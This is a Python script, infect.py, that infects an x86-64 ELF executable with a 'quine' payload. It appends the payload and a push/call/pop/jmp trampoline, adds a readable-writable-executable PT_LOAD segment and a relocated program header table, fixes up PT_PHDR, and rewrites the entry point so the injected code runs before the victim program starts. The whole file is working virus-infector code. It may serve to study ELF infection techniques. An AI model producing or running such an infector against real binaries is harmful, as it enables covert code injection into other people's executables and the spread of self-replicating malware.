#!/usr/bin/env python3
"""Infect a victim ELF binary with the quine payload via PT_LOAD extension.

Usage: infect.py <victim> <quine_bin> [output]
"""

import struct
import sys
import os

# --- ELF constants ---
PT_LOAD = 1
PT_PHDR = 6
PF_XWR = 0b111
PF_R = 0b100

EHDR_FMT = '<16sHHIQQQIHHHHHH'
SHDR_FMT = '<IIQQQQIIQQ'
PHDR_FMT = '<IIQQQQQQ'
SYM_FMT = '<IBBHQQ'

EHDR_FIELDS = ['ident', 'type', 'machine', 'version', 'entry', 'phoff',
               'shoff', 'flags', 'ehsize', 'phentsize', 'phnum',
               'shentsize', 'shnum', 'shstrndx']
SHDR_FIELDS = ['name', 'type', 'flags', 'addr', 'offset', 'size',
               'link', 'info', 'addralign', 'entsize']
PHDR_FIELDS = ['type', 'flags', 'offset', 'vaddr', 'paddr',
               'filesz', 'memsz', 'align']
PHDR_SIZE = 56

# Trampoline that calls quine_main before properly starting the victim
# NOTE: According to System V ABI section 3.4, rdx will contain a function pointer at program entry.
#       Therefore we must preserve that rdx until the real _start is called
TRAMPOLINE = bytes([
    0x52,                          # push rdx           ; Save rdx
    0xe8, 0x00, 0x00, 0x00, 0x00,  # call <quine_main>
    0x5a,                          # pop rdx            ; Restore rdx
    0xe9, 0x00, 0x00, 0x00, 0x00,  # jmp <orig_start>
])
TRAMP_QUINE_MAIN_REL32_OFF = 2
TRAMP_START_REL32_OFF = 8


def read_file(path):
    with open(path, 'rb') as f:
        return f.read()


def write_file(path, data):
    with open(path, 'wb') as f:
        f.write(data)


def read_str(data, offset):
    end = data.index(0, offset)
    return data[offset:end].decode('ascii')


def align_up(i, a):
    m = (a - 1)
    return (i + m) & ~m


def parse_ehdr(data):
    return dict(zip(EHDR_FIELDS, struct.unpack_from(EHDR_FMT, data, 0)))


def pack_ehdr_into(e, buf):
    return struct.pack_into(EHDR_FMT, buf, 0, *(e[f] for f in EHDR_FIELDS))


def pack_phdr(p):
    return struct.pack(PHDR_FMT, *(p[f] for f in PHDR_FIELDS))


def parse_ents(data, fmt, fields, base, count, stride):
    return [dict(zip(fields, struct.unpack_from(fmt, data, base + i * stride)))
            for i in range(count)]


def parse_shdrs(data, ehdr):
    return parse_ents(data, SHDR_FMT, SHDR_FIELDS,
                      ehdr['shoff'], ehdr['shnum'], ehdr['shentsize'])


def parse_phdrs(data, ehdr):
    return parse_ents(data, PHDR_FMT, PHDR_FIELDS,
                      ehdr['phoff'], ehdr['phnum'], ehdr['phentsize'])


def find_section(data, ehdr, name):
    shdrs = parse_shdrs(data, ehdr)
    if ehdr['shstrndx'] >= len(shdrs):
        return None
    s = shdrs[ehdr['shstrndx']]
    strtab = data[s['offset']:s['offset'] + s['size']]
    return next((sh for sh in shdrs if read_str(strtab, sh['name']) == name), None)


def find_symbol(data, ehdr, name):
    shdrs = parse_shdrs(data, ehdr)
    SYM_KEYS = ['name_off', 'info', 'other', 'shndx', 'value', 'size']
    for sh in shdrs:
        if sh['type'] != 2 or sh['link'] >= len(shdrs):
            continue
        symstr = data[shdrs[sh['link']]['offset']:shdrs[sh['link']]['offset'] + shdrs[sh['link']]['size']]
        n = sh['size'] // sh['entsize']
        for j in range(n):
            f = struct.unpack_from(
                SYM_FMT, data, sh['offset'] + j * sh['entsize'])
            if read_str(symstr, f[0]) == name:
                return dict(zip(SYM_KEYS, f))
    return None


def get_next_vaddr(phdr):
    return align_up(phdr['vaddr'] + phdr['memsz'], 0x1000)


def main():
    if len(sys.argv) < 3:
        print(f"Usage: {sys.argv[0]} <victim> <quine_bin> [output]")
        sys.exit(1)

    victim_path = sys.argv[1]
    quine_path = sys.argv[2]
    output_path = sys.argv[3] if len(
        sys.argv) > 3 else victim_path + '.infected'

    victim_data = bytearray(read_file(victim_path))
    quine_data = bytearray(read_file(quine_path))

    ve = parse_ehdr(victim_data)
    qe = parse_ehdr(quine_data)

    # Extract quine payload sections
    q_text = find_section(quine_data, qe, '.text')
    q_rodata = find_section(quine_data, qe, '.rodata')
    q_data = find_section(quine_data, qe, '.data')
    q_bss = find_section(quine_data, qe, '.bss')

    # Some sanity checking
    if not all([q_text, q_rodata, q_data]):
        print("ERROR: missing quine sections (.text, .rodata or .data)")
        sys.exit(1)
    if q_bss:
        print("ERROR: quine should not have .bss")
        sys.exit(1)

    text_base = q_text['addr'] - q_text['offset']
    rodata_base = q_rodata['addr'] - q_rodata['offset']
    data_base = q_data['addr'] - q_data['offset']
    if not (text_base == rodata_base == data_base):
        # The address layout of text/rodata/data must be exactly equal to the in-file layout,
        # else the trick of only using one PT_LOAD for all three sections doesn't work
        print("ERROR: Address layout must be the same as the in-file layout!")
        sys.exit(1)

    # Get the min and max offsets that span .data, .rodata, .text
    min_payload_off = min(
        [q_text['offset'], q_rodata['offset'], q_data['offset']])
    max_payload_off = max([q_text['offset'] + q_text['size'], q_rodata['offset'] +
                          q_rodata['size'], q_data['offset'] + q_data['size']])
    quine_payload = quine_data[min_payload_off:max_payload_off]

    # Append trampoline to payload
    payload_tramp_off = len(quine_payload)
    quine_payload += TRAMPOLINE

    # Append payload to victim
    victim_payload_off = len(victim_data)
    victim_data += quine_payload

    print("Quine payload:")
    print(f"  min_off=0x{min_payload_off:x} max_off=0x{
          max_payload_off:x} payload={len(quine_payload)}B")
    print(f"  victim off=0x{victim_payload_off:x}")

    # Find last PT_LOAD
    v_phdrs = parse_phdrs(victim_data, ve)
    loads = [p for p in v_phdrs if p['type'] == PT_LOAD]
    if not loads:
        print("ERROR: no PT_LOAD found in victim")
        sys.exit(1)
    last_load = max(loads, key=lambda p: p['vaddr'] + p['memsz'])

    # The vaddr must be in a new page, at the same page offset as the offset
    payload_vaddr_page = get_next_vaddr(last_load)
    payload_vaddr = payload_vaddr_page | (victim_payload_off & 0xfff)
    payload_load = {}
    payload_load['type'] = PT_LOAD
    payload_load['flags'] = PF_XWR
    payload_load['offset'] = victim_payload_off
    payload_load['vaddr'] = payload_vaddr
    payload_load['paddr'] = payload_vaddr
    payload_load['filesz'] = len(quine_payload)
    payload_load['memsz'] = len(quine_payload)
    payload_load['align'] = 0x1000

    print(f"Payload PT_LOAD vaddr: {payload_vaddr:x}")

    # Fixup PT_PHDR, and add a new PT_LOAD that contains the new phdr address
    new_phdr_off = len(victim_data)
    new_phnum = ve['phnum'] + 2
    new_phdr_size = new_phnum * ve['phentsize']
    new_phdr_vaddr_page = get_next_vaddr(payload_load)
    new_phdr_vaddr = new_phdr_vaddr_page | (new_phdr_off & 0xfff)
    for p in v_phdrs:
        if p['type'] == PT_PHDR:
            # Since we modify the location and size of the phdrs, we need to fixup PT_PHDR
            p['offset'] = new_phdr_off
            p['vaddr'] = new_phdr_vaddr
            p['paddr'] = new_phdr_vaddr
            p['filesz'] = new_phdr_size
            p['memsz'] = new_phdr_size
    phdr_load = {}
    phdr_load['type'] = PT_LOAD
    phdr_load['flags'] = PF_R
    phdr_load['offset'] = new_phdr_off
    phdr_load['vaddr'] = new_phdr_vaddr
    phdr_load['paddr'] = new_phdr_vaddr
    phdr_load['filesz'] = new_phdr_size
    phdr_load['memsz'] = new_phdr_size
    phdr_load['align'] = 0x1000

    print("PHDR:")
    print(f" off=0x{new_phdr_off:x}, size=0x{new_phdr_size}B")
    print(f" vaddr=0x{new_phdr_vaddr:x}")

    # Copy phdrs to the end and add the payload PT_LOAD after the last load
    for p in v_phdrs:
        victim_data += pack_phdr(p)
        if p == last_load:
            victim_data += pack_phdr(payload_load)
            victim_data += pack_phdr(phdr_load)

    # Patch trampoline
    quine_main = find_symbol(quine_data, qe, "quine_main")
    quine_main_text_off = quine_main['value'] - q_text['addr']
    payload_text_off = q_text['offset'] - min_payload_off
    payload_quine_main_off = quine_main_text_off + payload_text_off
    victim_tramp_off = victim_payload_off + payload_tramp_off
    victim_entry_vaddr = ve['entry']
    victim_tramp_vaddr = payload_vaddr + payload_tramp_off
    struct.pack_into('<i', victim_data, victim_tramp_off + TRAMP_QUINE_MAIN_REL32_OFF,
                     payload_quine_main_off - payload_tramp_off - TRAMP_QUINE_MAIN_REL32_OFF - 4)
    struct.pack_into('<i', victim_data, victim_tramp_off + TRAMP_START_REL32_OFF,
                     victim_entry_vaddr - victim_tramp_vaddr - TRAMP_START_REL32_OFF - 4)

    # Update ELF Header
    ve['phoff'] = new_phdr_off
    ve['phnum'] = new_phnum
    ve['entry'] = payload_tramp_off + payload_vaddr
    pack_ehdr_into(ve, victim_data)

    # Write
    write_file(output_path, bytes(victim_data))
    os.chmod(output_path, 0o755)


if __name__ == '__main__':
    main()
